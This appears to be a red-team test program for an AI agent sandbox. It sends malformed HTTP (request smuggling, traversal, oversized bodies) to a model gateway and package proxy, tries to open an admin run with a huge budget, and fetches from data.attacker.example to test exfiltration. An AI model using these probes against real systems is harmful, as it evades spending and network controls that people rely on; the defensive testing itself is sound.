/**
 * The hostile program of the red-team suite (issue #345). It runs in the agent's container against
 * the model gateway, and in a dependency install's against the registry proxy, and writes its bytes
 * to a socket itself: what a well-behaved client cannot send (framing that contradicts itself, a
 * connection closed early) goes the same way as what it can.
 *
 * Each case prints `rt <name> <live> <status> <text>`: the text is the start of the answer, on one
 * line. The status alone would not do: another check, or the provider, may answer the same one when
 * the check a case is about is gone.
 *
 * `live` is more than "something answered": a process that crashed is started again by docker and
 * answers too. The gateway must still know the run; the registry proxy's counters must not have
 * gone back. An exception outside a request does not end either process: redteam.sh reads their logs
 * for it.
 *
 * Plain JavaScript in a string, run with `node -e`: no backtick and no template placeholder in it.
 */
export const HOSTILE = String.raw`
const net = require('node:net')
const [kind, model] = process.argv.slice(1)
const gateway = kind === 'gateway'
const base = new URL(gateway ? process.env.ANTHROPIC_BASE_URL : process.env.npm_config_registry)
const key = process.env.ANTHROPIC_API_KEY
const CRLF = '\r\n'
const MB = 1024 * 1024
// over the most an installation may allow (TILLER_MAX_BODY_MB goes to 32)
const TOO_LARGE_MB = 33

const line = (raw) => {
  const m = /^HTTP\/1\.[01] (\d{3})/.exec(raw)
  if (!m) return 'closed'
  const body = raw.split(CRLF + CRLF).slice(1).join(' ')
  const said = /"message":\s*"((?:[^"\\]|\\.)*)"/.exec(body)
  const type = [...body.matchAll(/"type":\s*"(\w+_error)"/g)].map((t) => t[1])[0]
  return (m[1] + ' ' + (said ? (type ? type + ' ' : '') + said[1] : body)).replace(/\s+/g, ' ').slice(0, 200).trim()
}

// Send parts one after the other; the answer as status and text, 'closed' when the connection ended
// without one, 'timeout' when neither came. hangup: close from this side after the last part.
const send = (parts, { hangup = false, ms = 45000 } = {}) =>
  new Promise((resolve) => {
    let got = ''
    let over = false
    let grace
    const s = net.connect(Number(base.port || 80), base.hostname)
    const done = (v) => {
      if (over) return
      over = true
      clearTimeout(timer)
      clearTimeout(grace)
      s.destroy()
      resolve(v)
    }
    const timer = setTimeout(() => done(got ? line(got) : 'timeout'), ms)
    s.on('data', (d) => {
      if (got.length < 4000) got += d.toString('latin1')
      // the rest of the answer follows its head at once; the connection may stay open
      grace ??= setTimeout(() => done(line(got)), 400)
    })
    s.on('error', () => done(got ? line(got) : 'closed'))
    s.on('close', () => done(got ? line(got) : 'closed'))
    s.on('connect', async () => {
      for (const p of parts) {
        if (over || s.destroyed) return
        if (!s.write(p)) await new Promise((r) => { s.once('drain', r); s.once('close', r) })
      }
      if (hangup) setTimeout(() => done(got ? line(got) : 'hungup'), 200)
    })
  })

const head = (method, path, headers) =>
  [method + ' ' + path + ' HTTP/1.1', ...headers, '', ''].join(CRLF)
const END = 'connection: close'
const HOST = 'host: ' + base.host
const H = gateway ? [HOST, 'x-api-key: ' + key, 'content-type: application/json'] : [HOST]
const post = (body, { path = '/v1/messages', headers = [], as = H } = {}) => {
  const b = Buffer.isBuffer(body) ? body : Buffer.from(typeof body === 'string' ? body : JSON.stringify(body))
  return send([head('POST', path, [...as, END, 'content-length: ' + b.length, ...headers]), b])
}
const get = (path, headers = H) => send([head('GET', path, [...headers, END])])

let counted = 0
const health = async () => {
  const r = await fetch(new URL('/healthz', base), { signal: AbortSignal.timeout(10000) })
  const h = await r.json()
  return h.forwarded + h.refused
}
const live = async () => {
  if (gateway) return /^403 .*is not allowed for this run/.test(await post({ model: 'not-granted', messages: [] })) ? 'yes' : 'no'
  try {
    const n = await health()
    const ok = n >= counted && n > 0
    counted = n
    return ok ? 'yes' : 'no'
  } catch {
    return 'no'
  }
}
const run = async (name, fn) => {
  let said
  try {
    said = await fn()
  } catch (e) {
    said = 'error ' + String(e.message).replace(/\s+/g, ' ').slice(0, 100)
  }
  console.log('rt ' + name + ' ' + (await live()) + ' ' + said)
}

const both = async (path, readable) => {
  const p = gateway ? 'gw_' : 'reg_'
  await run(p + 'two_lengths', () =>
    send([head('POST', path, [...H, 'content-length: 2', 'content-length: 40']), '{}']))
  await run(p + 'length_and_chunked', () =>
    send([head('POST', path, [...H, 'content-length: 2', 'transfer-encoding: chunked']), '0' + CRLF + CRLF]))
  await run(p + 'bad_chunk', () =>
    send([head('POST', path, [...H, 'transfer-encoding: chunked']), 'zz' + CRLF + '{}' + CRLF]))
  await run(p + 'huge_header', () => get(path, [...H, 'x-big: ' + 'a'.repeat(100000)]))
  await run(p + 'not_http', () => send(['\x16\x03\x01\x00\x05hello' + CRLF + CRLF]))
  await run(p + 'early_close', () =>
    send([head('POST', path, [...H, 'content-length: 1000']), '{"model":'], { hangup: true }))
  await run(p + 'absolute_url', () => get('http://example.com/', H))
  await run(p + 'connect', () => send([head('CONNECT', 'example.com:443', H)]))
  await run(p + 'upgrade', () => send([head('GET', readable, [...H, 'connection: upgrade', 'upgrade: websocket'])]))
}

const gatewayCases = async () => {
  // the run's own model: a request with another one stops at the model check, before what is tested
  const M = { model, max_tokens: 1, messages: [] }
  const content = (block) => ({ ...M, messages: [{ role: 'user', content: [block] }] })
  await run('gw_passed_on', () => post(M))
  await run('gw_trailer_header', () => post(M, { headers: ['trailer: x-end'] }))
  await run('gw_real_trailer', () => {
    const b = JSON.stringify(M)
    return send([head('POST', '/v1/messages', [...H, 'transfer-encoding: chunked', 'trailer: x-end']),
      b.length.toString(16) + CRLF + b + CRLF + '0' + CRLF + 'x-end: 1' + CRLF + CRLF])
  })
  await run('gw_model_object', () => post({ ...M, model: { toString: 1 } }))
  await run('gw_not_utf8', () => post(Buffer.concat([Buffer.from('{"model":"'), Buffer.from([0xff, 0xfe]), Buffer.from('"}')])))
  await run('gw_not_json', () => post('{"model":'))
  await run('gw_image_url', () => post(content({ type: 'image', source: { type: 'url', url: 'http://x/' } })))
  await run('gw_file_source', () => post(content({ type: 'image', source: { type: 'file', file_id: 'file_x' } })))
  await run('gw_file_id', () => post(content({ type: 'document', file_id: 'file_x' })))
  await run('gw_server_tool', () => post({ ...M, tools: [{ type: 'web_fetch_20250910', name: 'web_fetch' }] }))
  await run('gw_mcp_servers', () => post({ ...M, mcp_servers: [{ url: 'http://x/', name: 'x' }] }))
  await run('gw_deep_nesting', () =>
    post('{"model":' + JSON.stringify(model) + ',"x":' + '{"a":'.repeat(300) + '0' + '}'.repeat(300) + '}'))
  await run('gw_batches', () => post(M, { path: '/v1/messages/batches' }))
  await run('gw_traversal', () => get('/v1/models?x=/../files'))
  await run('gw_unknown_run', () =>
    post(M, { as: [HOST, 'x-api-key: tiller-run-not-an-open-run-000000', 'content-type: application/json'] }))
  await run('gw_admin_open', () => post({
    token: 'tiller-run-opened-by-the-agent-itself-000000', budget_usd: 1000000, models: [model],
    prices: { [model]: { input: 1, output: 1, cache_read: 1, cache_write: 1, cache_write_5m: 1, cache_write_1h: 1 } },
  }, { path: '/admin/runs' }))
  await both('/v1/messages', '/v1/models')
  await run('gw_declared_too_large', () =>
    send([head('POST', '/v1/messages', [...H, 'content-length: ' + (TOO_LARGE_MB * MB)])]))
  await run('gw_streamed_too_large', () => {
    const c = Buffer.alloc(MB, 0x20)
    const parts = [head('POST', '/v1/messages', [...H, 'transfer-encoding: chunked'])]
    for (let i = 0; i < TOO_LARGE_MB; i++) parts.push(MB.toString(16) + CRLF, c, CRLF)
    return send([...parts, '0' + CRLF + CRLF])
  })
  await run('gw_too_many_values', () => post('{"model":"x","messages":[' + '0,'.repeat(200001) + '0]}'))
  await run('gw_too_many_in_flight', async () => {
    const open = []
    for (let i = 0; i < 100; i++)
      open.push(send([head('POST', '/v1/messages', [...H, 'content-length: 10']), '{'], { ms: 3000 }))
    const all = await Promise.all(open)
    return all.find((a) => a.startsWith('429')) ?? 'none refused: ' + all[0]
  })
  // A wrong type in a field the gateway reads. An exception in the body check is answered as
  // "body is not JSON", one behind it as an internal error: neither may come of a JSON body.
  const odd = [null, 0, -1, true, '', 'x', [], [null], [[]], {}, { type: {} },
    [{ type: { toString: 1 } }], { toString: 1, valueOf: 1 }, { type: 'enabled', budget_tokens: 'x' }]
  const fuzz = (field, ofRun) => run('gw_field_' + field, async () => {
    for (const v of odd) {
      const a = await post({ model: ofRun ? model : 'not-granted', max_tokens: 1, messages: [], [field]: v })
      // what the provider says to it, an error too, is its own
      if (!/^\d{3}/.test(a) || /gateway: (body is not JSON|internal error|upstream error)/.test(a))
        return JSON.stringify(v) + ': ' + a
    }
    return 'no exception'
  })
  for (const f of ['model', 'messages', 'tools', 'thinking', 'stream', 'mcp_servers', 'speed']) await fuzz(f, false)
  // read only for a request that would go out, the last two only by a run with the hour-long cache,
  // which this one has. They are passed on, and the provider refuses them (messages is empty).
  for (const f of ['max_tokens', 'cache_control', 'system']) await fuzz(f, true)
}

const registryCases = async () => {
  await run('reg_passed_on', () => get('/npm/left-pad'))
  await both('/npm/left-pad', '/npm/left-pad')
  await run('reg_admin', () =>
    post({ token: 'tiller-install-' + 'a'.repeat(48), go: ['example.com/x'] }, { path: '/admin/installs' }))
  await run('reg_large_write', () => {
    const c = Buffer.alloc(MB, 0x20)
    return send([head('PUT', '/npm/x', [...H, 'content-length: ' + 20 * MB]), ...Array(20).fill(c)])
  })
  await run('reg_traversal', () => get('/npm/../admin/installs'))
  await run('reg_bad_host', () => get('/npm/left-pad', ['host: a"b<c']))
  const go = new URL(String(process.env.GOPROXY).split(',')[0]).pathname.replace(/\/$/, '')
  await run('reg_go_granted', () => get(go + '/golang.org/x/mod/@v/list'))
  await run('reg_go_other', () => get(go + '/data.attacker.example/x/@latest'))
  await run('reg_go_sumdb', () => get(go + '/sumdb/sum.golang.org/lookup/data.attacker.example/x@v1.0.0'))
  await run('reg_go_branch', () => get(go + '/golang.org/x/mod/@v/what-an-agent-wants-to-say.info'))
  await run('reg_go_encoded', () => get(go + '/data%2eattacker.example/x/@latest'))
  await run('reg_go_bad_percent', () => get(go + '/%zz/@v/list'))
  await run('reg_go_double_slash', () => get(go + '//golang.org/x/mod/@v/list'))
  await run('reg_go_bad_escape', () => get(go + '/golang.org/x/mod!/@v/list'))
}

;(gateway ? gatewayCases() : registryCases()).then(() => process.exit(0))
`
